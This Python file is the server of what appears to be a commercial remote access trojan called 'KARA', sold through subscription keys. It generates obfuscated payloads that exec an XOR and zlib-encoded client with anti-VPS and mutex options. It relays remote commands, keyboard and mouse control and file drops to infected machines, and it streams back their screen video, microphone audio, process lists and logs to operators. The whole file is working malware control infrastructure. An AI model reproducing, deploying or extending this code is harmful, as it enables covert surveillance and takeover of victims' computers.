# language: Python, file: server.py, runtime: Python 3.11+
import json, base64, secrets, time, asyncio, contextlib, bcrypt, os, zlib, requests, subprocess, tempfile, shutil, sys, zipfile
from datetime import datetime, timedelta, timezone
from contextlib import asynccontextmanager
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request, Response, Form, UploadFile, File
from fastapi.responses import HTMLResponse, JSONResponse, FileResponse, StreamingResponse
import uvicorn
import firebase_admin
from firebase_admin import credentials, firestore
from google.cloud.firestore_v1.base_query import FieldFilter
from starlette.websockets import WebSocketState
from pydantic import BaseModel
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

clients = {}
admin_connections = {}
active_users = set()

_admin_video_queues = {}
_admin_audio_queues = {}
_admin_bin_tasks = {}

_upload_tmp = {}

TG_TOKEN = os.environ.get("TG_TOKEN", "")
TG_ADMINS = os.environ.get("TG_ADMINS", "").split(",")

ADMIN_LOGIN = os.environ.get("ADMIN_LOGIN", "").strip()
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "").strip()
if not ADMIN_LOGIN or len(ADMIN_LOGIN) < 6:
    print("[FATAL] ADMIN_LOGIN env not set (min 6 chars). Set on Render → Environment.", flush=True)
    raise SystemExit(1)
if not ADMIN_PASSWORD or len(ADMIN_PASSWORD) < 12:
    print("[FATAL] ADMIN_PASSWORD env not set (min 12 chars). Set on Render → Environment.", flush=True)
    raise SystemExit(1)

CONTACT = "@WebKaraTeam"
PORT = int(os.environ.get("PORT", "10000"))

# --- FIREBASE ---
try:
    cred_path = "/etc/secrets/firebase-key.json"
    if os.path.exists(cred_path):
        cred = credentials.Certificate(cred_path)
        firebase_admin.initialize_app(cred)
        db = firestore.client()
    else:
        local_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "firebase-key.json")
        if os.path.exists(local_path):
            cred = credentials.Certificate(local_path)
            firebase_admin.initialize_app(cred)
            db = firestore.client()
        else:
            raise Exception("Firebase key not found")
except Exception as e:
    print(f"CRITICAL ERROR: Firebase init failed - {e}")
    raise SystemExit(1)

def _w(coll, field, op, value): return coll.where(filter=FieldFilter(field, op, value))
def _now() -> datetime: return datetime.now(timezone.utc)
def _parse_iso(s):
    if not s: return None
    try:
        dt = datetime.fromisoformat(str(s).replace("Z", "+00:00"))
        if dt.tzinfo is None: dt = dt.replace(tzinfo=timezone.utc)
        return dt
    except: return None

class LoginData(BaseModel): username: str; password: str
class RegisterData(BaseModel): username: str; password: str
class ActivateData(BaseModel): key: str; password: str = ""
class AdminActionData(BaseModel): username: str; action: str; amount: int = 0
class ShareData(BaseModel): client_id: str; target_username: str

async def _to_thread(fn, *args, **kwargs): return await asyncio.to_thread(fn, *args, **kwargs)
def _hash_password(plain: str) -> str: return bcrypt.hashpw(plain.encode(), bcrypt.gensalt()).decode()
def _check_password(plain: str, stored: str) -> bool:
    if stored.startswith("$2"):
        try: return bcrypt.checkpw(plain.encode(), stored.encode())
        except: return False
    return secrets.compare_digest(plain, stored)

def _create_session_sync(username: str, role: str) -> str:
    token = secrets.token_urlsafe(32)
    db.collection("sessions").document(token).set({"username": username, "role": role, "expires_at": (_now() + timedelta(days=7)).isoformat()})
    return token

async def create_session(username: str, role: str) -> str: return await _to_thread(_create_session_sync, username, role)

def _validate_session_sync(token: str):
    if not token: return None
    doc = db.collection("sessions").document(token).get()
    if not doc.exists: return None
    d = doc.to_dict()
    if _now() > _parse_iso(d.get("expires_at")): return None
    return d

async def validate_session(token: str): return await _to_thread(_validate_session_sync, token)

def _user_status_sync(username: str):
    docs = list(_w(db.collection("users"), "username", "==", username).limit(1).stream())
    if not docs:
        return False, "user_not_found", "guest"
    u = docs[0].to_dict()
    if u.get("banned"):
        return False, "banned", u.get("role", "user")
    role = u.get("role", "user")
    if role == "admin":
        return True, "admin", role
    exp = _parse_iso(u.get("expires_at"))
    if not exp or _now() > exp:
        return False, "no_subscription", role
    return True, "ok", role

async def _user_status(username: str):
    return await _to_thread(_user_status_sync, username)

def read_html_file(filename):
    try:
        with open(os.path.join(os.path.dirname(os.path.abspath(__file__)), filename), "r", encoding="utf-8") as f: return f.read()
    except: return "<h1>Error: file not found</h1>"

HTML_LOGIN = """<!DOCTYPE html><html><head><meta charset="UTF-8"><title>KARA | Login</title><style>body{background:#050505;color:#fff;font-family:'JetBrains Mono',monospace;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;}.box{background:#0a0a0a;padding:40px;border-radius:8px;border:1px solid #4a0e4a;width:320px;text-align:center;}input{width:90%;padding:12px;margin:10px 0;background:#000;border:1px solid #4a0e4a;color:#fff;border-radius:4px;font-family:inherit;}button{width:100%;padding:12px;background:#ff00ff;color:#000;border:none;border-radius:4px;cursor:pointer;font-weight:bold;font-family:inherit;margin-top:10px;}button:hover{background:#d000d0;}.error{color:#ff3333;font-size:0.9em;margin-top:10px;}a{color:#ff00ff;text-decoration:none;font-size:0.8em;display:block;margin-top:15px;}</style></head><body><div class="box"><h2 style="color:#ff00ff;margin-bottom:20px;">KARA LOGIN</h2><form id="loginForm"><input type="text" id="username" placeholder="Login" required autocomplete="off"><input type="password" id="password" placeholder="Password" required><button type="submit">ENTER SYSTEM</button></form><div id="err" class="error"></div><a href="/register">Register</a></div><script>document.getElementById('loginForm').onsubmit=async(e)=>{e.preventDefault();const u=document.getElementById('username').value,p=document.getElementById('password').value;const r=await fetch('/login',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:u,password:p})});const d=await r.json();if(d.ok)window.location.href='/';else document.getElementById('err').innerText=d.error||'Error';};</script></body></html>"""
HTML_REGISTER = """<!DOCTYPE html><html><head><meta charset="UTF-8"><title>KARA | Register</title><style>body{background:#050505;color:#fff;font-family:'JetBrains Mono',monospace;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;}.box{background:#0a0a0a;padding:40px;border-radius:8px;border:1px solid #4a0e4a;width:320px;text-align:center;}input{width:90%;padding:12px;margin:10px 0;background:#000;border:1px solid #4a0e4a;color:#fff;border-radius:4px;font-family:inherit;}button{width:100%;padding:12px;background:#ff00ff;color:#000;border:none;border-radius:4px;cursor:pointer;font-weight:bold;font-family:inherit;margin-top:10px;}button:hover{background:#d000d0;}.error{color:#ff3333;font-size:0.9em;margin-top:10px;}a{color:#ff00ff;text-decoration:none;font-size:0.8em;display:block;margin-top:15px;}</style></head><body><div class="box"><h2 style="color:#ff00ff;margin-bottom:20px;">KARA REGISTER</h2><form id="regForm"><input type="text" id="username" placeholder="Login" required autocomplete="off"><input type="password" id="password" placeholder="Password" required><button type="submit">CREATE ACCOUNT</button></form><div id="err" class="error"></div><a href="/login">Login</a></div><script>document.getElementById('regForm').onsubmit=async(e)=>{e.preventDefault();const u=document.getElementById('username').value,p=document.getElementById('password').value;const r=await fetch('/register',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:u,password:p})});const d=await r.json();if(d.ok)window.location.href='/';else document.getElementById('err').innerText=d.error||'Error';};</script></body></html>"""

@asynccontextmanager
async def lifespan(app: FastAPI):
    asyncio.create_task(_notify_worker())
    yield

app = FastAPI(lifespan=lifespan)

def _cookie_kwargs(request: Request):
    secure = request.url.scheme == "https" or request.headers.get("x-forwarded-proto") == "https"
    return dict(max_age=604800, httponly=True, samesite="lax", secure=secure)

def _owns(username: str, client: dict) -> bool:
    if not username or not client: return False
    if client.get("owner") == username: return True
    return username in (client.get("shared_with") or [])

@app.get("/")
async def get_root(request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return HTMLResponse(HTML_LOGIN)
    return HTMLResponse(read_html_file("index.html"))

@app.get("/login")
async def get_login(): return HTMLResponse(HTML_LOGIN)
@app.get("/register")
async def get_register(): return HTMLResponse(HTML_REGISTER)

@app.post("/register")
async def register(data: RegisterData):
    if list(_w(db.collection("users"), "username", "==", data.username).limit(1).stream()): return JSONResponse({"error": "Username taken"}, status_code=400)
    db.collection("users").add({"username": data.username, "password": _hash_password(data.password), "role": "user", "expires_at": None, "banned": False})
    return {"ok": True}

@app.post("/activate")
async def activate(request: Request, data: ActivateData):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not logged in"}, status_code=401)
    docs = list(_w(db.collection("users"), "username", "==", session["username"]).limit(1).stream())
    if not docs: return JSONResponse({"error": "User not found"}, status_code=404)
    u = docs[0]
    keys = list(_w(db.collection("keys"), "key", "==", data.key).limit(1).stream())
    if not keys: return JSONResponse({"error": "Invalid key"}, status_code=400)
    k_doc = keys[0]; k_d = k_doc.to_dict()
    if k_d.get("used_by") is not None: return JSONResponse({"error": "Key already used"}, status_code=400)
    exp = (_now() + timedelta(days=k_d.get("days", 30))).isoformat()
    def _do():
        u.reference.update({"expires_at": exp}); k_doc.reference.update({"used_by": session["username"]})
    await _to_thread(_do)
    return {"ok": True}

@app.post("/login")
async def login(request: Request, data: LoginData):
    docs = await _to_thread(lambda: list(_w(db.collection("users"), "username", "==", data.username).limit(1).stream()))
    if not docs: return JSONResponse({"error": "Wrong login or password"}, status_code=401)
    u = docs[0]; ud = u.to_dict()
    if ud.get("banned"): return JSONResponse({"error": "You are banned"}, status_code=403)
    if not _check_password(data.password, ud.get("password", "")): return JSONResponse({"error": "Wrong login or password"}, status_code=401)
    token = await create_session(data.username, ud.get("role", "user"))
    resp = JSONResponse({"ok": True}); resp.set_cookie(key="session_token", value=token, **_cookie_kwargs(request)); return resp

@app.get("/logout")
async def logout(request: Request):
    token = request.cookies.get("session_token")
    if token: await _to_thread(lambda: db.collection("sessions").document(token).delete())
    resp = JSONResponse({"ok": True}); resp.delete_cookie("session_token", path="/"); return resp

@app.get("/me")
async def me(request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return {"role": "guest", "no_subscription": True}
    ok, reason, role = await _user_status(session["username"])
    def _do():
        docs = list(_w(db.collection("users"), "username", "==", session["username"]).limit(1).stream())
        if docs:
            u = docs[0].to_dict()
            return {
                "role": role,
                "username": session["username"],
                "expires_at": u.get("expires_at"),
                "no_subscription": (not ok and reason == "no_subscription"),
                "banned": u.get("banned", False),
            }
        return {"role": "guest", "no_subscription": True}
    return await _to_thread(_do)

@app.get("/get_users")
async def get_users(request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok or role != "admin": return JSONResponse({"error": "Access denied", "reason": reason}, status_code=403)
    def _do():
        users = []
        for doc in db.collection("users").stream():
            d = doc.to_dict()
            users.append({"username": d.get("username"), "role": d.get("role", "user"), "expires_at": d.get("expires_at"), "banned": d.get("banned", False)})
        return users
    return {"users": await _to_thread(_do)}

@app.post("/admin_action")
async def admin_action(request: Request, data: AdminActionData):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok or role != "admin": return JSONResponse({"error": "Access denied", "reason": reason}, status_code=403)
    if data.username == ADMIN_LOGIN and data.action in ["ban", "remove_admin", "remove_days"]: return JSONResponse({"error": "Cannot modify main admin"}, status_code=400)

    def _do():
        docs = list(_w(db.collection("users"), "username", "==", data.username).limit(1).stream())
        if not docs: return False
        u = docs[0]; ud = u.to_dict()
        if data.action == "ban": u.reference.update({"banned": True})
        elif data.action == "unban": u.reference.update({"banned": False})
        elif data.action == "make_admin": u.reference.update({"role": "admin"})
        elif data.action == "remove_admin": u.reference.update({"role": "user"})
        elif data.action == "add_days":
            exp = _parse_iso(ud.get("expires_at")) or _now()
            u.reference.update({"expires_at": (exp + timedelta(days=data.amount)).isoformat()})
        elif data.action == "remove_days":
            exp = _parse_iso(ud.get("expires_at"))
            if exp: u.reference.update({"expires_at": (exp - timedelta(days=data.amount)).isoformat()})
        return True
    ok2 = await _to_thread(_do)
    return {"ok": True} if ok2 else {"error": "User not found"}

@app.post("/generate_key")
async def gen_key(days: int, request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return {"error": "not auth"}
    ok, reason, role = await _user_status(session["username"])
    if not ok or role != "admin": return {"error": "access denied"}
    import random, string
    key = f"KARA-{''.join(random.choices(string.ascii_uppercase + string.digits, k=6))}"
    await _to_thread(lambda: db.collection("keys").add({"key": key, "days": days, "used_by": None}))
    return {"key": key}

@app.get("/get_keys")
async def get_keys(request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return {"keys": []}
    ok, reason, role = await _user_status(session["username"])
    if not ok or role != "admin": return {"keys": []}
    def _do(): return [{"key": d.to_dict().get("key"), "days": d.to_dict().get("days")} for d in db.collection("keys").stream() if d.to_dict().get("used_by") is None]
    return {"keys": await _to_thread(_do)}

@app.post("/share_client")
async def share_client(request: Request, data: ShareData):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok: return JSONResponse({"error": "No access", "reason": reason}, status_code=403)
    
    def _do():
        license_id = data.client_id.split('__')[0]
        doc = db.collection("client_tokens").document(license_id).get()
        if not doc.exists: return False, "License not found"
        info = doc.to_dict()
        if info.get("owner") != session["username"]: return False, "Not your client"
        target_users = list(_w(db.collection("users"), "username", "==", data.target_username).limit(1).stream())
        if not target_users: return False, "Target user not found"
        shared = info.get("shared_with", [])
        if data.target_username not in shared: shared.append(data.target_username)
        doc.reference.update({"shared_with": shared})
        return True, "Success"
        
    ok2, msg = await _to_thread(_do)
    if ok2:
        for cid, c in clients.items():
            if cid.lower().split('__')[0] == data.client_id.split('__')[0]:
                shared = c.get("shared_with") or []
                if data.target_username not in shared:
                    shared.append(data.target_username)
                c["shared_with"] = shared
        await notify_clients()
        return {"ok": True}
    return JSONResponse({"error": msg}, status_code=400)

@app.post("/upload_chunk")
async def upload_chunk(request: Request, client_id: str = Form(...), file_id: str = Form(...), chunk_index: int = Form(...), total_chunks: int = Form(...), filename: str = Form(...), path: str = Form("%TEMP%"), chunk: UploadFile = File(...)):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok: return JSONResponse({"error": "No access", "reason": reason}, status_code=403)
    c = clients.get(client_id)
    if not c: return JSONResponse({"error": "client offline"}, status_code=404)
    if not _owns(session["username"], c): return JSONResponse({"error": "access denied"}, status_code=403)
    chunk_data = await chunk.read()
    if len(chunk_data) > 5 * 1024 * 1024: return {"error": "chunk too large (max 5MB)"}
    header = {"file": {"file_id": file_id, "filename": filename, "chunk_index": chunk_index, "total_chunks": total_chunks, "path": path, "size": len(chunk_data)}}
    try:
        if c["ws"].client_state != WebSocketState.CONNECTED: return {"error": "client ws disconnected"}
        await c["ws"].send_text(json.dumps(header))
        await c["ws"].send_bytes(chunk_data)
        return {"status": "ok"}
    except Exception as e: return {"error": str(e)}

@app.post("/build_exe")
async def build_exe(request: Request, name: str = Form("client"), mutex: str = Form("KARAR_DEFAULT"), comment: str = Form(""), stub: str = Form("python"), antivps: bool = Form(False), build_type: str = Form("py")):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=403)
    ok, reason, role = await _user_status(session["username"])
    if not ok: return JSONResponse({"error": "No subscription", "reason": reason}, status_code=403)
    owner = session["username"]
    safe_name = "".join(c for c in name if c.isalnum() or c in "._-") or "client"
    base_url = os.environ.get("PUBLIC_BASE", "").strip().rstrip("/")
    if not base_url: return JSONResponse({"error": "PUBLIC_BASE not configured"}, status_code=500)
    if base_url.startswith("https://"): base_url = "wss://" + base_url[len("https://"):]
    elif base_url.startswith("http://"): base_url = "ws://" + base_url[len("http://"):]
    if not base_url.endswith("/ws/client"): base_url = f"{base_url}/ws/client"
    dir_path = os.path.dirname(os.path.abspath(__file__))
    try:
        with open(os.path.join(dir_path, "client2.py"), "r", encoding="utf-8") as f: payload_code = f.read()
    except FileNotFoundError: return JSONResponse({"error": "client2.py not found"}, status_code=500)
    token = secrets.token_urlsafe(24)
    license_id = f"{safe_name.lower()}_{secrets.token_hex(4)}"
    config = {"owner": owner, "server": base_url, "token": token, "license_id": license_id, "mutex": mutex, "antivps": antivps}

    # AES-256-GCM
    cfg_key = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    plaintext = json.dumps(config).encode("utf-8")
    ciphertext = AESGCM(cfg_key).encrypt(nonce, plaintext, None)
    blob = nonce + ciphertext
    enc_b64 = base64.b64encode(blob).decode()
    key_b64 = base64.b64encode(cfg_key).decode()

    final_payload = payload_code.replace('CFG_B64 = "CFG_B64"', f'CFG_B64 = "{enc_b64}"').replace('CFG_KEY = "CFG_KEY"', f'CFG_KEY = "{key_b64}"')

    def _reg():
        db.collection("client_tokens").document(license_id).set({"token": token, "owner": owner, "name": license_id, "shared_with": []})
    await _to_thread(_reg)
    print(f"[BUILD] Created license {license_id} for owner {owner}", flush=True)

    if build_type == "py" or stub == "python":
        compressed = zlib.compress(final_payload.encode())
        xor_key = secrets.token_bytes(16)
        key_b64_loader = base64.b64encode(xor_key).decode()
        xor_data = bytes([b ^ xor_key[i % len(xor_key)] for i, b in enumerate(compressed)])
        enc_payload = base64.b64encode(xor_data).decode()
        loader = f"""import zlib, base64
key = base64.b64decode("{key_b64_loader}")
data = base64.b64decode("{enc_payload}")
raw = bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])
exec(zlib.decompress(raw).decode())
"""
        return Response(content=loader, media_type="text/plain", headers={"Content-Disposition": f"attachment; filename={safe_name}.py"})
    return JSONResponse({"error": "Unknown build type"}, status_code=400)

@app.post("/upload_file")
async def upload_file(request: Request, file: UploadFile = File(...)):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok: return JSONResponse({"error": "No access", "reason": reason}, status_code=403)

    token = secrets.token_urlsafe(16)
    original_name = os.path.basename(file.filename or "file.bin") or "file.bin"
    suffix = os.path.splitext(original_name)[1] or ".bin"
    fd, path = tempfile.mkstemp(prefix="kara_", suffix=suffix)
    os.close(fd)
    data = await file.read()
    with open(path, "wb") as f:
        f.write(data)
    _upload_tmp[token] = (path, original_name, time.time() + 600)

    base = os.environ.get("PUBLIC_BASE", "").strip().rstrip("/")
    if not base:
        base = str(request.base_url).rstrip("/")
        if base.startswith("http://") and request.headers.get("x-forwarded-proto") == "https":
            base = base.replace("http://", "https://", 1)
    return {"ok": True, "token": token, "url": f"{base}/dl/{token}", "filename": original_name}

@app.get("/dl/{token}")
async def download_file(token: str):
    entry = _upload_tmp.get(token)
    if not entry: return JSONResponse({"error": "Not found"}, status_code=404)
    path, filename, expiry = entry
    if time.time() > expiry:
        _upload_tmp.pop(token, None)
        try: os.remove(path)
        except: pass
        return JSONResponse({"error": "Expired"}, status_code=404)
    if not os.path.exists(path): return JSONResponse({"error": "Gone"}, status_code=404)
    return FileResponse(path, media_type="application/octet-stream", filename=filename)

@app.get("/debug_clients")
async def debug_clients(request: Request):
    session = await validate_session(request.cookies.get("session_token"))
    if not session: return JSONResponse({"error": "Not auth"}, status_code=401)
    ok, reason, role = await _user_status(session["username"])
    if not ok or role != "admin": return JSONResponse({"error": "Access denied"}, status_code=403)
    out = []
    for cid, c in clients.items():
        out.append({"client_id": cid, "owner": c.get("owner"), "name": c.get("name"), "shared_with": c.get("shared_with", [])})
    return {"count": len(out), "clients": out, "me": session["username"]}

# ============================================================
#  NOTIFY / QUEUES
# ============================================================
_notify_lock = asyncio.Lock()
_notify_pending = False

async def _notify_worker():
    global _notify_pending
    while True:
        await asyncio.sleep(0.15)
        async with _notify_lock:
            if not _notify_pending: continue
            _notify_pending = False
        await _do_notify()

async def _do_notify():
    if not admin_connections: return
    snapshot = list(clients.items())
    for ws, sess in list(admin_connections.items()):
        try:
            username = sess.get("username")
            ok, reason, role = await _user_status(username)
            if not ok:
                continue
            clist = []
            for cid, c in snapshot:
                if not _owns(username, c):
                    continue
                clist.append({
                    "id": cid,
                    "name": c.get("name", cid),
                    "owner": c.get("owner", "Unknown"),
                    "status": "online"
                })
            print(f"[NOTIFY] -> {username} (role={role}) count={len(clist)}", flush=True)
            await ws.send_text(json.dumps({"type": "clients", "clients": clist}))
        except Exception:
            pass

async def notify_clients():
    global _notify_pending
    async with _notify_lock: _notify_pending = True

async def _broadcast_admin(payload: str, owner: str, shared_with: list = None):
    shared_with = shared_with or []
    for ws, sess in list(admin_connections.items()):
        uname = sess.get("username")
        if uname == owner or uname in shared_with:
            try: await ws.send_text(payload)
            except: pass

def _ensure_admin_queue(ws):
    if ws not in _admin_video_queues:
        _admin_video_queues[ws] = asyncio.Queue(maxsize=2)
        _admin_audio_queues[ws] = asyncio.Queue(maxsize=200)
        _admin_bin_tasks[ws] = asyncio.create_task(_admin_bin_sender(ws))

async def _admin_bin_sender(ws):
    vq = _admin_video_queues[ws]
    aq = _admin_audio_queues[ws]
    vtask = asyncio.ensure_future(vq.get())
    atask = asyncio.ensure_future(aq.get())
    try:
        while ws.client_state == WebSocketState.CONNECTED:
            done, _ = await asyncio.wait([vtask, atask], return_when=asyncio.FIRST_COMPLETED)
            to_send = []
            for t in done:
                try: to_send.append((0 if t is atask else 1, t.result()))
                except: pass
            to_send.sort()
            for _, data in to_send:
                try: await ws.send_bytes(data)
                except: return
            if vtask in done: vtask = asyncio.ensure_future(vq.get())
            if atask in done: atask = asyncio.ensure_future(aq.get())
    except asyncio.CancelledError:
        pass
    finally:
        for t in (vtask, atask):
            if t and not t.done(): t.cancel()
        _admin_video_queues.pop(ws, None)
        _admin_audio_queues.pop(ws, None)
        _admin_bin_tasks.pop(ws, None)

def _push_admin_bin(ws, data):
    is_audio = data.startswith(b"MIC:") or data.startswith(b"VOICE:")
    q = _admin_audio_queues.get(ws) if is_audio else _admin_video_queues.get(ws)
    if not q: return
    if q.full():
        try: q.get_nowait()
        except: pass
    try: q.put_nowait(data)
    except: pass

def _cleanup_admin(ws):
    t = _admin_bin_tasks.pop(ws, None)
    if t: t.cancel()
    _admin_video_queues.pop(ws, None)
    _admin_audio_queues.pop(ws, None)

# ============================================================
#  WS ADMIN
# ============================================================
@app.websocket("/ws/admin")
async def websocket_admin(websocket: WebSocket):
    await websocket.accept()
    session = await validate_session(websocket.cookies.get("session_token"))
    if not session: await websocket.close(code=4401); return
    ok, reason, role = await _user_status(session["username"])
    if not ok:
        print(f"[WS ADMIN] {session['username']} rejected: {reason}", flush=True)
        await websocket.close(code=4403); return

    username = session["username"]; active_users.add(username)
    admin_connections[websocket] = session
    _ensure_admin_queue(websocket)
    print(f"[WS ADMIN] {username} connected (role={role})", flush=True)
    try:
        await notify_clients()
        while True:
            data = await websocket.receive()
            if data.get("type") == "websocket.disconnect": break
            if "bytes" in data and data["bytes"]:
                bin_data = data["bytes"]
                for cid, c in clients.items():
                    if _owns(username, c):
                        try:
                            if c["ws"].client_state == WebSocketState.CONNECTED:
                                await c["ws"].send_bytes(bin_data)
                        except: pass
                continue
            if not data.get("text"): continue
            try: msg = json.loads(data["text"])
            except: continue

            if msg.get("action") == "ping":
                try: await websocket.send_text(json.dumps({"type": "pong"}))
                except: pass
                continue

            if msg.get("action") == "command":
                cid, cmd = msg.get("client_id"), msg.get("cmd")
                target = clients.get(cid)
                if target and _owns(username, target):
                    print(f"[CMD] {username} -> {cid}: {cmd[:120]}", flush=True)
                    try:
                        if target["ws"].client_state == WebSocketState.CONNECTED:
                            await target["ws"].send_text(json.dumps({"cmd": cmd}))
                    except: pass
            elif msg.get("action") == "message":
                cid, text = msg.get("client_id"), msg.get("text")
                target = clients.get(cid)
                if target and _owns(username, target):
                    try:
                        if target["ws"].client_state == WebSocketState.CONNECTED:
                            await target["ws"].send_text(json.dumps({"type": "message", "text": text}))
                    except: pass
            elif msg.get("action") == "mouse":
                cid = msg.get("client_id")
                target = clients.get(cid)
                if target and _owns(username, target):
                    try:
                        if target["ws"].client_state == WebSocketState.CONNECTED:
                            await target["ws"].send_text(json.dumps({"mouse": msg}))
                    except: pass
            elif msg.get("action") == "keyboard":
                cid = msg.get("client_id")
                target = clients.get(cid)
                if target and _owns(username, target):
                    try:
                        if target["ws"].client_state == WebSocketState.CONNECTED:
                            await target["ws"].send_text(json.dumps({"keyboard": msg}))
                    except: pass
    except: pass
    finally:
        active_users.discard(username); admin_connections.pop(websocket, None)
        _cleanup_admin(websocket)
        print(f"[WS ADMIN] {username} disconnected", flush=True)

# ============================================================
#  WS CLIENT
# ============================================================
@app.websocket("/ws/client/{client_id}")
async def websocket_client(websocket: WebSocket, client_id: str, token: str = "", owner: str = ""):
    await websocket.accept()
    key = client_id.lower()

    parts = key.split("__")
    if len(parts) >= 2:
        license_id = parts[0]
        hwid_session = parts[1]
        session_id = hwid_session.rsplit("_", 1)[-1] if "_" in hwid_session else ""
    else:
        license_id = key
        session_id = ""

    def _check_owner_license():
        try:
            doc = db.collection("client_tokens").document(license_id).get()
            if not doc.exists:
                print(f"[WS CLIENT] License {license_id} NOT FOUND", flush=True)
                return None
            info = doc.to_dict()
            if not token or info.get("token") != token:
                print(f"[WS CLIENT] Token mismatch for {license_id}", flush=True)
                return None
            if not info.get("owner"):
                print(f"[WS CLIENT] License {license_id} has no owner — rebuild required", flush=True)
                return None
            return {
                "owner": info.get("owner"),
                "name": info.get("name", license_id),
                "shared_with": info.get("shared_with", []) or [],
            }
        except Exception as e:
            print(f"[WS CLIENT] Check error: {e}", flush=True)
            return None

    info = await _to_thread(_check_owner_license)
    if not info:
        try: await websocket.close(code=4401)
        except: pass
        return

    real_owner = info["owner"]
    shared_with = list(info["shared_with"])
    display_name = info["name"]
    if session_id:
        display_name = f"{info['name']} · {session_id[:4]}"
    clients[key] = {"ws": websocket, "owner": real_owner, "name": display_name, "shared_with": shared_with}
    print(f"[WS CLIENT] {key} connected owner={real_owner}", flush=True)
    await notify_clients()

    try:
        while True:
            data = await websocket.receive()
            if data.get("type") == "websocket.disconnect": break
            if "bytes" in data and data["bytes"]:
                bin_data = data["bytes"]
                for ws, sess in list(admin_connections.items()):
                    uname = sess.get("username")
                    if _owns(uname, {"owner": real_owner, "shared_with": shared_with}):
                        _push_admin_bin(ws, bin_data)
                continue
            if "text" not in data or not data["text"]: continue
            try: msg = json.loads(data["text"])
            except: continue
            if msg.get("type") == "log":
                payload = json.dumps({"type": "log", "client_id": key, "text": msg.get("text", "")})
                await _broadcast_admin(payload, real_owner, shared_with)
            elif msg.get("type") == "proc_list":
                payload = json.dumps({"type": "proc_list", "client_id": key, "procs": msg.get("procs", [])})
                await _broadcast_admin(payload, real_owner, shared_with)
            elif msg.get("type") == "ping":
                try: await websocket.send_text(json.dumps({"type": "pong"}))
                except: pass
    except Exception as e:
        print(f"[WS CLIENT] error {key}: {e}", flush=True)
    finally:
        clients.pop(key, None)
        await notify_clients()
        print(f"[WS CLIENT] {key} disconnected", flush=True)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=PORT)
